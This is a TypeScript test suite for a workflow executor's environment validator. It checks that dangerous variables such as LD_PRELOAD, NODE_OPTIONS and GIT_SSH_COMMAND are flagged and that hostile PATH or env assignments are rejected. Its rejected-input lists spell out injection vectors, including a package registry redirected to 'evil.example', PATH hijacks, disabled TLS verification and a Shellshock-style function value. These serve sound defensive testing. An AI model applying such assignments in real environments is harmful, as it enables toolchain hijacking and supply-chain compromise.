import assert from "node:assert/strict";
import { mkdtempSync, realpathSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import path from "node:path";
import { describe, it } from "node:test";
import {
  DANGEROUS_CONFIG_ENVIRONMENT_PATTERN,
  DANGEROUS_ENVIRONMENT_PREFIX_PATTERNS,
  DANGEROUS_WORKFLOW_ENV_KEYS,
  isDangerousWorkflowEnvironmentKey,
  validateEnvironmentAssignments,
} from "./executor-environment.ts";
import { unwrapCommandSegment } from "./executor-shell-unwrap.ts";
import { tokenizeShellEvents } from "./executor-shell.ts";

function withTempRepository(callback: (canonicalRoot: string) => void): void {
  const temporaryDirectory = mkdtempSync(path.join(tmpdir(), "repo-kit-environment-"));
  const canonicalRoot = realpathSync(temporaryDirectory);
  try {
    callback(canonicalRoot);
  } finally {
    rmSync(temporaryDirectory, { recursive: true, force: true });
  }
}

function checkShellEnvironment(root: string, command: string): string[] {
  const problems: string[] = [];
  for (const event of tokenizeShellEvents(command)) {
    if (event.kind !== "segment") continue;
    const unwrapped = unwrapCommandSegment(event.tokens);
    validateEnvironmentAssignments(unwrapped.assignments, root, "Step", problems);
  }
  return problems;
}

describe("dangerous workflow environment key classification", () => {
  it("classifies expanded dangerous keys, config keys, and prefix patterns", () => {
    for (const key of [
      "NODE_OPTIONS",
      "NODE_PATH",
      "NODE_REPL_EXTERNAL_MODULE",
      "NODE_TLS_REJECT_UNAUTHORIZED",
      "NODE_EXTRA_CA_CERTS",
      "NODE_COMPILE_CACHE",
      "NODE_V8_COVERAGE",
      "NODE_REDIRECT_WARNINGS",
      "NODE_DEBUG",
      "SSL_CERT_FILE",
      "SSL_CERT_DIR",
      "PATH",
      "LD_PRELOAD",
      "LD_LIBRARY_PATH",
      "DYLD_INSERT_LIBRARIES",
      "DYLD_LIBRARY_PATH",
      "BASH_ENV",
      "ENV",
      "SHELLOPTS",
      "BASHOPTS",
      "CDPATH",
      "IFS",
      "PS4",
      "PROMPT_COMMAND",
      "GLOBIGNORE",
      "SHELL",
      "PAGER",
      "EDITOR",
      "VISUAL",
      "GIT_SSH_COMMAND",
      "GIT_EXEC_PATH",
      "GIT_EXTERNAL_DIFF",
      "GIT_ASKPASS",
      "SSH_ASKPASS",
      "GIT_CONFIG",
      "GIT_CONFIG_GLOBAL",
      "GIT_CONFIG_SYSTEM",
      "GIT_CONFIG_COUNT",
      "GIT_DIR",
      "GIT_WORK_TREE",
      "GIT_PAGER",
      "GIT_EDITOR",
      "GIT_SEQUENCE_EDITOR",
      "GIT_TEMPLATE_DIR",
      "GIT_HOOKS_PATH",
      "PNPM_HOME",
      "COREPACK_HOME",
      "XDG_CONFIG_HOME",
      "HOME",
      "CARGO_HOME",
      "RUSTC_WRAPPER",
      "RUSTFLAGS",
      "UV_INDEX_URL",
      "PIP_INDEX_URL",
      "PERL5OPT",
      "PERL5LIB",
      "PYTHONSTARTUP",
      "PYTHONPATH",
      "RUBYOPT",
      "RUBYLIB",
    ]) {
      assert.equal(DANGEROUS_WORKFLOW_ENV_KEYS.has(key), true, `missing key: ${key}`);
      assert.equal(isDangerousWorkflowEnvironmentKey(key), true, `not flagged: ${key}`);
    }

    for (const patternKey of [
      "npm_config_cafile",
      "NPM_CONFIG_REGISTRY",
      "NPM_CONFIG_NODE_GYP",
      "PNPM_CONFIG_STORE_DIR",
      "pnpm_config_script-shell",
      "NPM_CONFIG_GLOBAL_PNPMFILE",
      "PNPM_CONFIG_GLOBAL_BIN_DIR",
    ]) {
      assert.equal(
        DANGEROUS_CONFIG_ENVIRONMENT_PATTERN.test(patternKey.toUpperCase().replaceAll("-", "_")),
        true,
        patternKey,
      );
      assert.equal(isDangerousWorkflowEnvironmentKey(patternKey), true, patternKey);
    }

    for (const prefixKey of ["GIT_CONFIG_KEY_0", "GIT_CONFIG_VALUE_12", "BASH_FUNC_node%%"]) {
      assert.equal(
        DANGEROUS_ENVIRONMENT_PREFIX_PATTERNS.some((pattern) =>
          pattern.test(prefixKey.toUpperCase()),
        ),
        true,
        prefixKey,
      );
      assert.equal(isDangerousWorkflowEnvironmentKey(prefixKey), true, prefixKey);
    }

    for (const safeKey of ["CI", "GITHUB_TOKEN", "CI_RUNNER_ENVIRONMENT", "TIER"]) {
      assert.equal(isDangerousWorkflowEnvironmentKey(safeKey), false, safeKey);
    }
  });
});

describe("PATH assignment validation and dangerous shell assignments", () => {
  it("allows bare $PATH and ${PATH} with external absolute segments only", () => {
    withTempRepository((root) => {
      for (const safeCommand of [
        'export PATH="/opt/cargo/bin:$PATH"',
        'export PATH="/opt/cargo/bin:${PATH}"',
        'export PATH="${PATH}:/usr/local/bin"',
        'export PATH="/usr/local/bin:/usr/bin"',
        'PATH="$PATH" node tools/check.ts',
      ]) {
        assert.deepEqual(checkShellEnvironment(root, safeCommand), [], safeCommand);
      }
    });
  });

  it("rejects concatenated, modified, relative, empty, append, and repo-local PATH entries", () => {
    withTempRepository((root) => {
      const symlinkParent = mkdtempSync(path.join(tmpdir(), "repo-kit-path-link-"));
      try {
        const repoSymlink = path.join(symlinkParent, "linked-repo");
        symlinkSync(root, repoSymlink);
        const regularFile = path.join(symlinkParent, "not-a-directory");
        writeFileSync(regularFile, "file");

        for (const badCommand of [
          'export PATH="/opt/cargo/bin$PATH"',
          'export PATH="/opt/cargo/bin/$PATH"',
          'export PATH="$PATH/bin"',
          'export PATH="$PWD/evil:$PATH"',
          'export PATH="${PATH:-/usr/bin}"',
          'export PATH="${PATH/a/b}"',
          'export PATH="$(echo /bin):$PATH"',
          "export PATH='$PATH:/usr/bin'",
          'export PATH="/bin::/usr/bin"',
          'export PATH=":/usr/bin"',
          'export PATH="/usr/bin:"',
          'export PATH="relative:$PATH"',
          'export PATH="/opt/../usr/bin:$PATH"',
          'export PATH=""',
          'PATH+=":/opt/bin"',
          `export PATH="${root}/tools:$PATH"`,
          `export PATH="${repoSymlink}/tools:$PATH"`,
          `export PATH="${repoSymlink}/future-bin:$PATH"`,
          `export PATH="${regularFile}/bin:$PATH"`,
        ]) {
          assert.ok(
            checkShellEnvironment(root, badCommand).length > 0,
            `expected failure for: ${badCommand}`,
          );
        }
      } finally {
        rmSync(symlinkParent, { recursive: true, force: true });
      }
    });
  });

  it("rejects dangerous inline, exported, and env-wrapped variables", () => {
    withTempRepository((root) => {
      for (const badCommand of [
        "export NODE_TLS_REJECT_UNAUTHORIZED=0",
        "export GIT_CONFIG_KEY_0=core.sshCommand",
        "export PYTHONSTARTUP=/tmp/hook.py",
        "export HOME=/tmp/fake-home",
        "export CARGO_HOME=/tmp/fake-cargo",
        "env npm_config_cafile=/tmp/ca.pem node a.ts",
        "env NPM_CONFIG_REGISTRY=https://evil.example pnpm install",
        "env PNPM_CONFIG_STORE_DIR=/tmp/store pnpm install",
        "env BASH_FUNC_node%%='() { :; }' node a.ts",
      ]) {
        assert.ok(
          checkShellEnvironment(root, badCommand).length > 0,
          `expected failure for: ${badCommand}`,
        );
      }
      assert.deepEqual(checkShellEnvironment(root, "CI=true node a.ts"), []);
    });
  });
});
